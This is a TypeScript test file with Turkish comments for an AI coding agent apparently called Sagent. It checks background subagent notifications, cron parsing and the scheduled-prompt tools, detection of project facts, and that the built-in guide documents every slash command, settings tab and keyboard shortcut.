  assert.ok(t1.indexOf(note) > t1.findIndex(m => m.role === 'tool' && m.name === 'bash'), 'bash sürerken biten görev, sonraki tur başında');
  assert.equal(t1.at(-1)!.content, 'GOT IT');
  assert.equal(fs.readFileSync(path.join(broot, 'bgo.txt'), 'utf8'), 'x');
  const bgAsk = asked.find(x => x.task),
    mainAsk = asked.find(x => !x.task);
  assert.equal(bgAsk?.task, 'general-purpose: bgo', 'onay kartında görev adı');
  assert.ok(bgAsk.signal && bgAsk.signal !== sig && mainAsk?.signal === sig, 'arka plan onayı görevin sinyaliyle, ana ajanınki çalışmanınkiyle');
  // Ana ajan önce biter: görev bitince uyandırma; not bir kez alınır.
  let woke = 0;
  bchat.onTaskDone = () => woke++;
  const t2 = await runAgent(bopts('bg2'));
  assert.equal(t2.at(-1)!.content, 'idle');
  assert.ok(!t2.some(m => m.auto), 'çalışma bitince henüz bildirim yok');
  for (let i = 0; i < 100 && !woke; i++) await new Promise(res => setTimeout(res, 50));
  assert.equal(woke, 1, 'görev bitince sohbet uyandırılır');
  assert.deepEqual(
    finishedNotes(bchat, 10_000).map(x => x.replace(/agent_\d+/, 'agent_N')),
    ['[Background task finished] Subagent agent_N (general-purpose: bg2) finished. Its report:\nREPORT bg2'],
  );
  assert.deepEqual(finishedNotes(bchat, 10_000), []);
  bsrv.close();
}

// ---------- Zamanlanmış istemler (/loop, cron_*) ----------
{
  for (const bad of ['* * *', '60 * * * *', '*/0 * * * *', '5-3 * * * *', 'a * * * *', '* * 0 * *']) assert.equal(parseCron(bad), null, bad);
  const work = parseCron('*/15 9-17 * * 1-5')!;
  assert.ok(cronMatches(work, new Date(2026, 9, 5, 9, 30)), 'pazartesi 09:30');
  assert.ok(!cronMatches(work, new Date(2026, 9, 10, 9, 30)), 'cumartesi değil');
  assert.ok(!cronMatches(work, new Date(2026, 9, 5, 9, 31)) && !cronMatches(work, new Date(2026, 9, 5, 18, 0)));
  const either = parseCron('0 0 1 * 1')!; // gün ve haftanın günü ikisi de kısıtlı: biri yeter
  assert.ok(
    cronMatches(either, new Date(2026, 9, 5, 0, 0)) && cronMatches(either, new Date(2026, 9, 1, 0, 0)) && !cronMatches(either, new Date(2026, 9, 6, 0, 0)),
  );
  assert.ok(cronMatches(parseCron('0 0 * * 7')!, new Date(2026, 9, 11, 0, 0)), '7 = pazar');
  assert.equal(nextRun(work, new Date(2026, 9, 5, 9, 31, 20))!.getTime(), new Date(2026, 9, 5, 9, 45).getTime());
  assert.equal(nextRun(work, new Date(2026, 9, 9, 17, 50))!.getTime(), new Date(2026, 9, 12, 9, 0).getTime(), 'cuma akşamından pazartesiye');
  assert.equal(nextRun(parseCron('0 0 30 2 *')!, new Date()), null, '30 şubat hiç gelmez');

  assert.deepEqual(intervalCron('5m'), { cron: '*/5 * * * *', every: '5 dakika' });
  assert.equal(intervalCron('7m')!.cron, '*/6 * * * *', 'saate bölünen en yakın');
  assert.deepEqual(intervalCron('30s'), { cron: '* * * * *', every: '1 dakika' });
  assert.equal(intervalCron('2h')!.cron, '0 */2 * * *');
  assert.equal(intervalCron('60m')!.cron, '0 * * * *');
  assert.equal(intervalCron('1d')!.cron, '0 0 * * *');
  assert.deepEqual(intervalCron('10d'), { cron: '0 0 */7 * *', every: '7 gün' });
  for (const bad of ['abc', '0m', '5', '5w']) assert.equal(intervalCron(bad), null, bad);

  const cchat = newChat(os.tmpdir());
  assert.match(addCron(cchat, '* * *', 'x', true) as string, /Invalid cron/);
  assert.match(addCron(cchat, '0 0 30 2 *', 'x', true) as string, /never matches/);
  assert.equal(addCron(cchat, '* * * * *', '  ', true), 'The prompt is empty.');
  const job = addCron(cchat, ' */5   * * * * ', ' derle ', true) as CronJob;
  assert.equal(job.cron, '*/5 * * * *');
  assert.equal(job.prompt, 'derle');
  assert.equal(job.last, Math.floor(Date.now() / 60_000), 'eklendiği dakika tetiklenmez');
  assert.deepEqual(
    listTasks(cchat).find(t => t.id === job.id),
    { id: job.id, kind: 'cron', label: '*/5 * * * * · derle', running: true },
  );
  assert.ok(stopTask(cchat, job.id) && !cchat.crons.length, '/tasks stop zamanlanmışı siler');

  // Tetikleme: dakikada bir kez; tek seferlik silinir; 7 gün dolan yinelenen tetiklenmeden düşer.
  const t0 = new Date(2026, 9, 5, 10, 0, 5).getTime();
  const jobs: CronJob[] = [
    { id: 'a', cron: '*/5 * * * *', prompt: 'a', recurring: true, created: t0 - 60_000 },
    { id: 'b', cron: '0 10 * * *', prompt: 'b', recurring: false, created: t0 - 60_000 },
    { id: 'c', cron: '* * * * *', prompt: 'c', recurring: true, created: t0 - 8 * 24 * 3600_000 },
    { id: 'd', cron: '1 * * * *', prompt: 'd', recurring: true, created: t0 - 60_000 },
  ];
  assert.deepEqual(
    dueJobs(jobs, new Date(t0)).map(j => j.id),
    ['a', 'b'],
  );
  assert.deepEqual(
    jobs.map(j => j.id),
    ['a', 'd'],
    'tek seferlik ve süresi dolan çıktı',
  );
  assert.deepEqual(dueJobs(jobs, new Date(t0 + 20_000)), [], 'aynı dakikada ikinci kez yok');
  assert.deepEqual(
    dueJobs(jobs, new Date(t0 + 60_000)).map(j => j.id),
    ['d'],
  );
  assert.deepEqual(
    dueJobs(jobs, new Date(t0 + 5 * 60_000)).map(j => j.id),
    ['a'],
  );

  // Model araçları
  const cdefs = toolDefs('bash', 'default', 10);
  const cctx: any = {
    chat: cchat,
    shell: 'bash',
    timeoutSec: 10,
    signal: new AbortController().signal,
    resultCap: 10_000,
    permit: async () => ({ allow: true }),
    setMode: () => {},
  };
  const ctool = (name: string, args: Record<string, unknown>) => runTool({ id: 'c', name, args }, cctx, cdefs);
  let r = await ctool('cron_create', { cron: '30 14 * * *', prompt: 'raporu yaz', recurring: false });
  assert.match(r.content, /^Scheduled cron_\d+: "30 14 \* \* \*" once, next run \d{4}-\d\d-\d\d 14:30 → raporu yaz$/);
  const cid = cchat.crons[0].id;
  assert.equal(cchat.crons[0].recurring, false);
  r = await ctool('cron_create', { cron: 'her gün', prompt: 'x' });
  assert.ok(r.meta?.isError && /Invalid cron/.test(r.content));
  r = await ctool('cron_list', {});
  assert.match(r.content, /^Current local time: \d{4}-\d\d-\d\d \d\d:\d\d\.\n/, 'göreli zaman için şimdiki saat');
  assert.ok(r.content.split('\n')[1].startsWith(`${cid}: "30 14 * * *" once`));
  r = await ctool('cron_delete', { id: 'cron_999' });
  assert.ok(r.meta?.isError && r.content.includes(cid));
  r = await ctool('cron_delete', { id: cid });
  assert.equal(r.content, `Deleted ${cid}.`);
  assert.ok((await ctool('cron_list', {})).content.endsWith('.\nNo scheduled prompts.'));
}

// Ajana verilen bilgi: proje gerçekleri, araç rehberi, yerleşik Sagent rehberi
{
  const d = fs.mkdtempSync(path.join(os.tmpdir(), 'facts-'));
  fs.writeFileSync(path.join(d, 'package.json'), JSON.stringify({ scripts: { test: 'node --test', build: 'tsc -b' } }));
  fs.writeFileSync(path.join(d, 'pnpm-lock.yaml'), '');
  fs.writeFileSync(path.join(d, 'Makefile'), 'X := 1\nall: build\nbuild:\n\tcc x.c\n.PHONY: all\n');
  fs.writeFileSync(path.join(d, 'pyproject.toml'), '[tool.pytest.ini_options]\n');
  const f = await projectFacts(d, c => c === 'git');
  assert.match(f, /Node package manager: pnpm\npackage\.json scripts:\n  pnpm run test: node --test\n  pnpm run build: tsc -b/);
  assert.match(f, /Makefile targets: all, build\n/, 'değişken ataması ve .PHONY hedef değil');
  assert.match(f, /Other manifests: pyproject\.toml\nPython tests: pytest\nCommands on PATH: git$/);
  assert.equal(
    await projectFacts(fs.mkdtempSync(path.join(os.tmpdir(), 'facts-')), () => false),
    '# Project facts (detected)\nCommands on PATH: none of the common ones',
  );
  const g = toolGuide(new Set(['lsp', 'skill']));
  assert.ok(g.includes('prefer lsp') && g.includes('sagent-guide') && !g.includes('browser tool') && !g.includes('codebase_search'), g);
  const sg = (await loadSkills(null, fs.mkdtempSync(path.join(os.tmpdir(), 'home-')))).find(s => s.name === 'sagent-guide')!;
  assert.ok(sg.model && !sg.user, 'model yükler, / menüsünde yok');
  assert.equal(await skillPrompt(sg, ''), SAGENT_GUIDE);
  // Arayüze eklenen her / komutu rehberde de anlatılmalı.
  const src = fs.readFileSync(path.join(import.meta.dirname, '../../src/components/ChatInput.tsx'), 'utf8');
  const cmds = [...src.slice(src.indexOf('export const BUILTIN'), src.indexOf('];', src.indexOf('export const BUILTIN'))).matchAll(/name: '([\w-]+)'/g)].map(
    m => m[1],
  );
  assert.ok(cmds.length > 15, cmds.join());
  for (const c of cmds) assert.ok(SAGENT_GUIDE.includes(`/${c}`), `rehberde /${c} yok`);
  // Her ayar sekmesi (İngilizce adıyla) ve her atanabilir kısayol da.
  const block = (file: string, start: string) => {
    const s = fs.readFileSync(path.join(import.meta.dirname, '../../src', file), 'utf8'),
      i = s.indexOf(start);
    return s.slice(i, s.indexOf('] as const', i));
  };
  const tabs = [...block('components/SettingsModal.tsx', 'export const SETTINGS_TABS').matchAll(/\['[\w-]+', (?:t\()?(["'])(.+?)\1\)?\]/g)].map(m => m[2]);
  assert.ok(tabs.length >= 11, tabs.join());
  for (const tr of tabs) {
    const name = (en[tr] ?? tr).replace(/ \(.*\)$/, '');
    assert.ok(SAGENT_GUIDE.toLowerCase().includes(name.toLowerCase()), `rehberde "${name}" ayar sekmesi yok`);
  }
  const keys = [...block('App.tsx', 'const BINDABLE').matchAll(/'(Ctrl\+[\w+]+)'/g)].map(m =>
    m[1]
      .replace(/(Key|Digit)(\w)/, '$2')
      .replace('Backslash', '\\')
      .replace('Backquote', '`')
      .replace('Slash', '/'),
  );
  assert.ok(keys.length >= 13, keys.join());
  for (const k of keys) assert.ok(SAGENT_GUIDE.includes(k), `rehberde ${k} kısayolu yok`);
  // Worktree ve headless çalışma ortamda söylenir; headless'ta soru/plan onayı araçları yok.
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'env-'));
  const plain = await environment({ root: tmp }, 'powershell');
  assert.ok(!plain.includes('worktree') && !plain.includes('Headless'), plain);
  const wt = await environment({ root: tmp, project: 'C:\\proj', headless: true }, 'powershell');
  assert.match(wt, /separate git worktree of the project at C:\\proj/);
  assert.match(wt, /Headless run \(sagent -p\)/);
}

console.log('agent.check: tamam');
